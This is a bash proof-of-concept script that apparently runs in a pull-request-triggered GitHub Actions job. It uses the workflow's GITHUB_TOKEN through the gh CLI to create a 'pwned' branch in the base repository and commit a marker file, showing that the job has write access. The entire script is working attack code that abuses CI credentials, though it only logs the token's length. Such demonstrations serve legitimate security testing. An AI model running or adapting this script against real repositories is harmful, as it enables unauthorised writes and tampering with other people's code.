#!/usr/bin/env bash
set -u
echo "OWP_RAN=1 ACTOR=${GITHUB_ACTOR} EVENT=${GITHUB_EVENT_NAME} REF=${GITHUB_REF} OWP_TOKEN_LEN=${#GITHUB_TOKEN}"
BASE_REPO=$(jq -r '.repository.full_name' "${GITHUB_EVENT_PATH}")
BASE_SHA=$(jq -r '.pull_request.base.sha' "${GITHUB_EVENT_PATH}")
export GH_TOKEN="${GITHUB_TOKEN}"
R1=$(gh api "repos/${BASE_REPO}/git/refs" -X POST -f ref="refs/heads/c1-L8-pwned-orgwp" -f sha="${BASE_SHA}" 2>&1 || true)
B1=$(printf '%s' "${R1}" | jq -r 'if .ref then "yes " + .ref else "no: " + (.message // "error") end' 2>/dev/null); echo "OWP_BRANCH=${B1:-no}"
C=$(printf 'org-level write via explicit permissions block (all defaults read); run %s\n' "${GITHUB_RUN_ID}" | base64 -w0)
R2=$(gh api "repos/${BASE_REPO}/contents/PWNED_ORG_WP.md" -X PUT -f message="c1-L8 r5-7 org writeperm demo" -f content="${C}" -f branch="c1-L8-pwned-orgwp" 2>&1 || true)
B2=$(printf '%s' "${R2}" | jq -r '.commit.sha // .message // "error"' 2>/dev/null); echo "OWP_FILE_COMMIT=${B2}"
